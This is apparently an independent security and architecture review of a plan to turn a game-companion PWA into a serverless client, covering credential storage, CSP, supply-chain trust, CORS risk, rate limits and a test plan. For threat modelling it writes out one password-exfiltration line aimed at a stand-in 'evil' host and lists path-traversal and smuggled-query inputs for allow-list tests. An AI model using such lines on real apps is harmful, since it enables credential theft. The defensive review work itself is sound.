# Serverless PWA (direct-to-game) design review

- Date: 2026-12-29. Reviewer: independent architecture/security review (read-only).
- Inputs read: `app/server/server.mjs`, `app/web/src/api/{http,index}.ts`, `app/web/public/sw.js`, `app/web/index.html`, `app/web/vite.config.ts`, `docs/adr/0001-0006`, `docs/FEATURES.md`, grep of `app/web/src` for storage, HTML sinks and raw `/api/` calls.
- Extra fact checked during this review: the game's CORS preflight (IIS / ASP.NET) answers **without `Access-Control-Max-Age`**. Browsers then keep a preflight for only about 5 s, so **almost every API call costs two HTTP requests** (OPTIONS + the real one). Every call has to be preflighted anyway, because the login travels in custom headers.

## 0. Verdict in one paragraph

The direct design works, and it has one real privacy advantage: users' passwords go only to the game, never to the project owner. But it changes the security model in a way that is hard to undo. Today the password never reaches the browser, and the BFF is a **security boundary**: XSS in the PWA cannot spend X-Coins past the cap or call `resign`. After the change, any script running on the app's origin holds the plain-text game password and can call any game endpoint. The guards stop protecting against attackers. They become **safety rails against our own bugs and misclicks**. That is acceptable for an account owner using his own account, but it must be written down honestly in a new ADR (0007, `needs-owner`, approval gate 1: security/auth model). It also needs four conditions the current plan lacks:
1. a **dedicated origin** (not a shared `<user>.github.io`);
2. a **strict meta CSP plus Trusted Types**;
3. **attested, verifiable releases**;
4. a **transport seam instead of patching `window.fetch`**.

## 1. Decisive risks, ranked

### R1 (critical): shared origin on GitHub Pages
A project site at `joao-rovers.github.io/<repo>/` shares the origin `https://joao-rovers.github.io` with the owner's user site and **every other Pages project of that account, now and in the future**. localStorage, IndexedDB, Cache Storage and the cookie jar are per origin, so any other repo's Pages content (a demo, a fork preview, a compromised dependency in an unrelated repo) can read the stored game password.
- **Recommendation (free):** create a dedicated GitHub organisation (for example `xtratime-app`) and publish its *org site* repo `xtratime-app.github.io`. You get your own origin, served at path `/`. This also fixes the base-path problem: the app hard-codes `/sw.js`, `/manifest.webmanifest`, `/icons/...` and router paths at the root.
- A custom domain also works, but it costs money (approval gate 3) and brings a domain-lapse/takeover risk.
- Never deploy PR previews on the same origin.

### R2 (critical): supply-chain trust of a hosted app that sees passwords
Self-hosting meant each user trusted their own build. Hosting means every user trusts whoever can change the Pages deployment: the owner's GitHub account, a CI workflow, an action, or an npm package that runs at build time. A malicious deploy reaches everyone on their **next navigation**, because `sw.js` is network-first for navigations and calls `skipWaiting()` on install.

Recommendations:
- **Deploy only through Actions** (`actions/deploy-pages`), only from signed tags, with the `production` environment needing João's approval. Pin every action by commit SHA, use `npm ci` with the lockfile and `permissions:` set to the minimum. Use a hardware security key for 2FA on the owner and org accounts.
- **Make builds reproducible and attest them** (`actions/attest-build-provenance`). Publish a `SHA256SUMS` of `dist/` in each GitHub Release, and add a small `verify` script plus a scheduled Action that downloads the live site and compares hashes, opening an issue on mismatch. This detects a tampered deploy; it does not prevent one.
- **SRI:** adding `integrity=` to same-origin assets gives nothing, because whoever can change the assets can also change `index.html`. Rule instead: **no third-party script, style or font at runtime, ever** (true today: 3 runtime deps, all bundled). Enforce it with a build test that scans `dist/` for external URLs.
- **Service-worker update policy:** keep fast automatic updates. Pinning ("trust on first use", update only after the user agrees) slows down security fixes and confuses users. Show the build id and a link to the matching release in Settings so careful users can verify it.
- **Self-host option stays first-class:** "download the release zip and serve it from any static host", or keep running the Node server. Document it as the answer for people who do not want to trust the hosted copy.

### R3 (high): credential storage
The game has no token. It accepts only `User-Id` + `Password` on every call, so "remember me" means "store the real password", which users often reuse on other sites. What each option really protects against:

| Option | Protects against | Does NOT protect against | Cost |
|---|---|---|---|
| Memory only (re-login each launch) | the password sitting on disk; later XSS once the tab is closed | XSS while the app is open | login on every cold start (often on iOS) |
| localStorage | nothing beyond the origin boundary | XSS, same-origin code, disk forensics; a synchronous API, so values are easy to dump | none |
| IndexedDB (plain) | same as localStorage; slightly less exposed to naive scrapers | same | async wrapper |
| IndexedDB + non-extractable WebCrypto key | copying the stored value *as text* | XSS (it can call `decrypt`); disk forensics (the key is stored in the same profile) | complexity, little gain |
| Passphrase-encrypted (PBKDF2 at 600k+ iterations, or Argon2 in WASM, then AES-GCM) | stolen device or profile while the app is locked; other code on the origin while locked | XSS after unlock; weak PINs (a 4-6 digit PIN falls to offline brute force in seconds) | a passphrase at every launch, about as much friction as typing the game password |

**Recommendation:**
- Two modes. **"Remember on this device"** stores plain values in IndexedDB, behind a one-time notice: "anyone or any program with access to this browser profile can read it". **"Don't remember"** keeps them in memory only and is the default on shared devices; offer it in the login form.
- Do **not** ship passphrase or PIN encryption in v1. It looks like protection without defending against the real threats (R1, R2, R4), and it adds forgotten-passphrase support work.
- Keep a single credential record with a schema version. Wipe it on logout and when the game rejects it at `/api/session`. Never put it in a URL, a log, `/api/diag`, an export or an error message. Port `redact()`.

### R4 (high): XSS and CSP with no response headers
Good news from the grep: no `dangerouslySetInnerHTML`, `innerHTML`, `eval` or `new Function` in `src`. The real XSS input is **text written by other players** (press articles, comments, team, league and arena names). React escapes text, so the danger is `href` values or future HTML/markdown rendering.

**Meta CSP limits:** it must be the first element in `<head>`. It cannot carry `frame-ancestors`, `report-uri`/`report-to` or `sandbox`, and there is no `X-Frame-Options` or HSTS control (Pages does force HTTPS).

Recommended meta CSP:
```
default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data: blob: <game image hosts>;
connect-src 'self' https://api.xperteleven.com; manifest-src 'self'; worker-src 'self'; font-src 'self';
base-uri 'none'; form-action 'none'; object-src 'none'; require-trusted-types-for 'script'; trusted-types 'none'
```
- `require-trusted-types-for` is enforced in Chromium only. It is still worth having: it turns any future `innerHTML` into an error.
- React's `style={{...}}` uses the CSSOM, which CSP does not block, so `style-src 'self'` works. Check that no `style="..."` markup ends up in `dist/index.html`. List the real logo/image hosts behind `logoBaseUrl` before setting `img-src`.
- `connect-src` limits `fetch` exfiltration, but not navigation (`location = 'https://evil/?' + pw`). It is defence in depth, not containment.
- **Clickjacking:** add a frame-buster (`if (top !== self) document.body.replaceChildren()` and refuse to render). Every irreversible write already sits behind a confirmation sheet; keep it that way.
- Add an ESLint/grep check that bans `dangerouslySetInnerHTML` and any `href` built from game data unless it goes through a `safeUrl()` that allows only `https:` and in-app paths.

### R5 (high): dependence on the game's CORS policy
`Allow-Origin: *` together with headers echoed back verbatim looks like a framework default (`AllowAnyOrigin`), not a deliberate policy. One config change, or an `Origin` allow-list added because of this project, ends browser access **for every user at once**. ADR 0006 accepted takedown risk, but this is a cheaper kill switch than a takedown request.
- **Fallback:** keep the Node BFF **working and tested in CI**, not "only for future push". The direct and BFF modes must stay one build flag apart, with the same React code. Documented plan B: "run the self-hosted server" (Docker or Node).
- **Do not** run a public shared proxy. It would hold every user's password, cost money (gate 3) and concentrate the ToS risk on the owner.
- **Detection:** described in section 4, item 1.

### R6 (medium-high): the guards are now advisory, plus a scope conflict
What still protects the user: bodies built and validated by the app (bet, canvas, face, applyTeam), allow-list typos, misclicks, retry loops, the exact-price confirmation (428), daily public caps (good-citizen limits), and the free-only check on `hireStaff`. These still matter, because most game writes cannot be undone.

What is no longer protected: anything against code running in the page (XSS, a malicious deploy, an extension). The user can also bypass the caps through devtools or by clearing storage. **For the account owner, bypassing their own caps is acceptable.** The caps exist to protect the user from the tool, not the game from the user. Say so in SECURITY.md.

**Scope conflict to resolve before porting:** FEATURES.md says the owner put *anything paid with X-Coins, and renaming* out of scope (2026-12-29). ADR 0006 promises "X-Coins, renaming, paid staff blocked". Yet `server.mjs` ships `/api/paid/*`, the paid switch and paid canvas/face unlocks. **Recommendation: leave paid routes out of the public build at compile time** (`VITE_PAID=0`, tree-shaken), so the virtual server refuses any `price > 0`. Keep them only in self-host builds if João wants them. This keeps ADR 0006's honest-client promise and removes the highest-liability code from the hosted app. *(Decision for João.)*

Porting notes:
- Caps and `spentToday` must be per account, persisted in IndexedDB and taken under `navigator.locks` so two tabs cannot both pass. If the counter record is corrupt, **refuse the public write** (fail closed).
- Rebuild the free `hireStaff` body as `{id, name, period}` from the profile. Today the server forwards the client's raw body after checking only `id` and `period`.
- GETs are not allow-listed today. Add a GET allow-list in direct mode: ASP.NET routes are case-insensitive, and a GET with side effects must never be reachable through a generic path.

### R7 (medium): iOS storage eviction
In Safari (not installed), ITP deletes all storage a script can write, after 7 days of browser use without the user interacting with the site. That covers localStorage, IndexedDB, Cache Storage and the SW registration. Home Screen web apps are exempt from that 7-day rule. They do get **their own, separate storage** (a user who installs must log in again and loses data kept in Safari), and they can still be evicted under storage pressure.

Mitigations:
- Call `navigator.storage.persist()` after login and show the result in diagnostics.
- Tell iOS users to install the app.
- Credential loss is cheap (log in again). **History loss is not**, because the game only shows "now". Add **export/import of history and watchlist as JSON**, a "last backup" nudge, and a one-time import from the BFF's `data/history/*.json` and `watchlist.json` for the owner's existing data.

### R8 (medium): honest identification
Browsers will not let JS set `User-Agent`: Chromium and Safari ignore it, and Firefox's behaviour should not be relied on. What the game sees instead:
- **`Origin: https://<app origin>`**, set by the browser and impossible for page JS to fake. It is the most honest identifier available.
- The browser's own UA.
- Our `App-Version` and `Platform: Web`.

Recommendations:
- Send `App-Version: <name>/<semver>` and `Platform: Web`. First check on the test account that a non-numeric `App-Version` does not trigger the game's forced-update path (`New-Game`/version logic); fall back to the plain semver.
- Optionally add `X-Client: <name>/<ver> (+repo URL)`. The preflight allows it, it adds no request (calls are preflighted anyway), and it gives the game a clean way to tell us apart or block us, which is the point of ADR 0006.
- Leave the default referrer policy: cross-origin requests send only the origin.
- Update ADR 0006's mitigation text: "User-Agent" becomes "Origin + App-Version (+ X-Client)".

### R9 (medium): request rate without a shared server
Without the server, the app loses the shared face cache (each `canvasObject` is about 700 KB; a cold squad is about 20 × 0.7 = 14 MB per new user), the concurrency limit of 2, the negative cache, and the wallet and canvas caches. **Requests also double** because of preflights (see the fact above). Multiple tabs multiply the 30 s watcher poll.

Recommendations, all in `direct/upstream.ts`:
- a single global token bucket (about 1 request/s sustained, burst 6, at most 4 in flight; `canvasObject` limited to 2);
- coordination across tabs with Web Locks, and one *leader tab* that polls (BroadcastChannel);
- pause polling when `document.hidden`;
- honour `429`/`Retry-After`, with jittered exponential back-off on 5xx and network errors;
- a circuit breaker after N failures;
- face descriptors cached in IndexedDB for 30 days, with the 10/2-minute negative cache;
- extend `requestBudget.test.tsx` to count **upstream** fetches in direct mode, preflights included (×2).

### R10: things in `server.mjs` with no safe browser equivalent

| Server feature | Browser reality | What to do |
|---|---|---|
| Password never reaches the client | impossible by definition | ADR 0007; R1-R4 |
| 30-minute background snapshots | no background execution (Periodic Background Sync is Chromium-only, installed, engagement-gated; nothing on iOS) | snapshot on open/focus if more than 6 h old; trends will have gaps (say so in the UI) |
| Access gate, HttpOnly signed cookie, Origin CSRF check, IP lockout | not needed (no server) | `/api/gate/status` answers `{required:false, unlocked:true}` |
| `/api/diag` (cgroup, host load) | no equivalent | client diagnostics: build, storage estimate and `persisted()`, last 40 calls with path and status (no query, no body), upstream latency, CORS probe result |
| Spend and bet log on the server console | no trusted log | local action log in IndexedDB, visible to the user (advisory, can be edited) |
| One cache shared by all clients | per browser | IndexedDB caches with TTLs |
| Future push notifications | need a server (Web Push + VAPID) | out of v1, as planned |

## 2. Module structure and migration order

### Design correction: do not patch `window.fetch`
A global patch catches calls nobody intended, depends on load order (a call made before the patch is installed goes to Pages and gets a 404 HTML page), and fights the tests that already stub `fetch`. Add a **transport seam** instead:

`type Transport = (req: Request) => Promise<Response>`

- `http.ts` `request()`, `faceCache.ts`, `faceEditor.ts` and `AccessGate.tsx` call `transport(...)`.
- BFF mode uses `fetch`; direct mode uses `directTransport`. React code stays unchanged, the existing tests keep stubbing `fetch` in BFF mode, and `http.ts` keeps its 401 rules and its `errorMessage` normalisation for both modes.
- A Service-Worker virtual server was also considered and rejected: Shift-reload bypasses the SW, the first visit is not controlled by it, it is killed on iOS, and it is harder to debug.

### Proposed `app/web/src/direct/` layout

| Module | Role |
|---|---|
| `index.ts` | `directTransport`: parse the `Request`, route it, build the `Response` (status, JSON, `X-Spent`) |
| `router.ts` | route table (list below), catch-all `404 {error:'not found'}` |
| `upstream.ts` | **the only module that calls the game**: base URL, headers, 20 s timeout, rate limiter, back-off, circuit breaker, X-Coins drop watcher (warning toast), `redact` |
| `credentials.ts` | `CredentialStore` (memory or IndexedDB), versioned, tolerant of corruption |
| `session.ts` | session, login, logout, team switch |
| `guards.ts` | re-exports **`app/shared/guards.mjs`**: pure `WRITE_ALLOW`, `GET_ALLOW`, body validators, `PUBLIC_CAPS`. `server.mjs` imports the same file (no dependencies), so the two cannot drift |
| `caps.ts` | daily counters per account and UTC day, IndexedDB + Web Locks, fail closed |
| `compose.ts` | pure `composeCanvasBody(info, changes, allowedTypes) -> {body, price}` for both canvas and face (today the server has two near-identical copies), plus `composeBet(round, choices)` |
| `bet.ts`, `canvas.ts`, `faces.ts`, `staff.ts` | composite routes |
| `history.ts`, `watchlist.ts` | IndexedDB stores, limits (400 entries, 200 items, 40 KB), export/import |
| `wallet.ts`, `paid.ts` | `paid.ts` only when `VITE_PAID=1` |
| `diag.ts`, `cors.ts` | client diagnostics; CORS probe and error classification |
| `db.ts`, `coord.ts` | hand-written IndexedDB wrapper (no new dependency), memory fallback, quota handling; Web Locks / BroadcastChannel leader election |

### Routes to reproduce exactly

**Session and local data**
- `GET /api/session`
- `POST /api/session/login`
- `POST /api/session/logout`
- `POST /api/session/team`
- `GET /api/history?team_id=&snapshot=1`
- `GET /api/watchlist`, `PUT /api/watchlist`
- `GET /api/wallet`

**Composite writes**
- `POST /api/bet/place` (`X-Confirm-Bet`)
- `GET /api/canvas/options?type=1|2|3`, `POST /api/canvas/save`
- `GET /api/face?player_id=`, `GET /api/face/options?player_id=`, `POST /api/face/save`

**Generic proxy**
- `GET /api/x/<name>[?q]` (now with a GET allow-list)
- `POST /api/x/<name>[?q]`: `WRITE_ALLOW` plus validators for `trainPlayer`, `buyTacticsReport`, `evaluate`, `press`, `pressComment`, `kudos`, `applyTeam`, `createLeague`, `checkLeagueName`, `searchLeague`, and free-only `hireStaff`

**Stubs or replacements**
- `GET /api/gate/status` (stub)
- `GET /api/diag` (replaced by client diagnostics)

**Self-host only, or dropped (R6)**
- `POST /api/paid/settings`, `POST /api/paid/hireStaff`, `POST /api/paid/changePlayerName`
- `POST /api/gate`

### Migration order
Each step is a separate PR; direct mode stays behind `VITE_DIRECT=1` until step 9.
0. ADR 0007 (`needs-owner`): serverless model, dedicated origin, paid features excluded, residual risks.
1. Transport seam (no change in behaviour); move `server.mjs` guards into `app/shared/guards.mjs` (server tests stay green).
2. `db`, `credentials`, `upstream` (limiter and back-off), `session`, read-only `/api/x` GETs. Dogfood read-only.
3. `POST /api/x` allow-list, validators and caps.
4. Composite routes: `staff` (free), `bet`, `compose`/`canvas`/`face`, `faces` cache.
5. `history` / `watchlist` in IndexedDB, export/import, importer from the BFF data folder.
6. `wallet`; `paid` only if João keeps it for self-host builds.
7. Diagnostics, CORS probe and banner, `persist()`, iOS install hint.
8. Hosting: org Pages site, meta CSP + Trusted Types, frame-buster, SPA fallback (`404.html` = `index.html`, or switch to hash routes; check that the SW still caches the shell when a deep link answers 404), Pages workflow with attestations, `SHA256SUMS`, verify job.
9. Closed beta, then publish.

## 3. Tests that must exist before publishing

1. **Write allow-list:** a table of every name *not* in `WRITE_ALLOW` → 403 and **zero upstream calls** (spy on `upstream`). Include `resign`, `sackPlayer`, `startSeason`, `placeBet`, `saveCanvasObjectItems`, `changePlayerName`, `verifyGooglePurchase`, `updateSettings`, `acceptBid`, case variants (`ReSign`), `%2F`, `../`, a query smuggled through `?`, and non-POST/GET methods → 405. A matching GET allow-list test.
2. **Body validators:** valid and invalid tables for every guarded write (extra keys, wrong types, lengths, bare-integer bodies, `searchLeague` with exactly one key).
3. **Daily caps:** a public write is refused at N+1 with no upstream call; counters reset at the UTC day boundary (fake timers), are kept per account, survive a reload, a corrupt counter fails closed, and two concurrent tabs cannot both pass (simulate the lock).
4. **Paid (or its absence):** in the public build, any `price > 0` on canvas or face → 403, and `/api/paid/*` → 404. If kept: switch off → 403; missing or wrong `X-Confirm-Spend` → 428 with the game's price and no POST; cap → 429; insufficient coins → 409; spend recorded from the observed X-Coins difference.
5. **Free-only `hireStaff`:** cost 0 → forwarded with a **rebuilt** `{id, name, period}`; cost > 0, missing period, `staffProfile` error or non-JSON answer → 403 with no POST.
6. **`applyTeam` / `createLeague` / `checkLeagueName`:** strict bodies, `leagueType ∈ {0,1,2}`, password length, daily cap.
7. **Bet place:** round closed → 409; already bet → 409; `roundId` mismatch → 409; wrong `X-Confirm-Bet` → 428; a missing or extra match → 400; stake outside the limits → 409. The POST body is the whole round with `yourBet` set for every game.
8. **Canvas/face compose (pure):** unknown option → 400; colour not in `colorIds` → 400; item count limits; already-unlocked or already-worn items cost 0; upstream body has `svgObjects: null`; golden snapshot from real fixtures.
9. **Session:** login 200/201 stores the record (in the chosen mode) and failure stores nothing, answering `401 {error}`; logout wipes credentials *and* per-account caches; team switch rejects an unknown team; a network error gives `upstreamError` and does **not** log out; a stored password the game now rejects gives `authenticated:false` and wipes it.
10. **401 semantics:** the virtual server's `401 {error}` fires `onUnauthorized`; the game's `401 {Message}` (the `leagueAdmin` case) does not; the `success:true` + `errorMessage` normalisation still applies in direct mode.
11. **Storage corruption and unavailability:** invalid JSON, wrong schema, or missing fields in credentials, history, watchlist, caps or faces → safe defaults with no crash, credentials discarded. Also IndexedDB unavailable (private mode) → memory fallback, and `QuotaExceededError` on history writes.
12. **No secret leaks:** the password never appears in thrown errors, `console` output (spy), diagnostics output, exports, URLs or the action log.
13. **Rate and budget:** concurrency limit, `Retry-After` honoured, back-off, circuit breaker, polling paused while hidden, one leader tab; the direct-mode `requestBudget` test counts upstream calls, including a cold face cache.
14. **Build and hosting checks** on `dist/`:
    - the meta CSP is the first child of `<head>`;
    - there are no inline scripts and no external URLs in `dist/`;
    - the SW ignores `/api/`, and `BUILD_ID` matches;
    - a parity test runs the shared guard table against both `server.mjs` and `direct/`.

## 4. Top 5 production failures and how to detect them

1. **The game closes CORS or blocks our Origin:** total outage for every user, all at once.
   - Detect it in the client by classifying a fetch `TypeError` together with `navigator.onLine` and a `mode:'no-cors'` probe (an opaque success plus a CORS failure means "blocked, not offline"). Show a banner that points to the self-host fallback.
   - Also add a **scheduled GitHub Action** (daily) that sends the unauthenticated preflight with our `Origin` and opens an issue when `Allow-Origin` or `Allow-Headers` change.
2. **Malicious or tampered deploy** (account, workflow or dependency compromised) that steals passwords.
   - Detect it with the scheduled live-hash check against the release `SHA256SUMS` and the attestations, plus GitHub audit-log and Dependabot alerts. Have a documented response: take the site down, publish an advisory, tell users to change their game password.
3. **Local data loss** (iOS eviction, cleared site data, moving from Safari to the installed app).
   - Detect it in diagnostics (`persisted()`, oldest snapshot date, gaps of more than 3 days in the history series) and with an in-app "you have no backup since X" nudge.
4. **Request storm** (multiple tabs, poll or retry loop, cold face cache, ×2 preflights) that makes the game rate-limit or block the Origin for everyone.
   - Detect it with a per-session request counter and its hard ceiling (breaker trips, message shown), a CI request-budget test in direct mode, and the 429 count shown in diagnostics.
5. **API contract drift** (the game changes `betRound`, `staffProfile`, `canvasObject` or the protocol version), so a write is built wrongly and cannot be undone, or a guard passes on a field that no longer exists.
   - Prevent it by validating the shape of every response used to build a write and **failing closed** (409 "the game changed, update the app").
   - Detect it with `New-Game` / protocol-version headers shown in diagnostics, the X-Coins drop warning, the local action log, and fixture-based contract tests refreshed every release against the test account.

## Decisions needed from João
1. Approve ADR 0007 (the security model changes from "server holds the secret" to "browser holds the secret").
2. A dedicated GitHub org for an own `*.github.io` origin (free), or a paid custom domain.
3. Leave paid/X-Coin routes out of the public build (recommended).
4. Whether a non-numeric `App-Version` and an `X-Client` header may be sent (honest identification; test on the test account first).
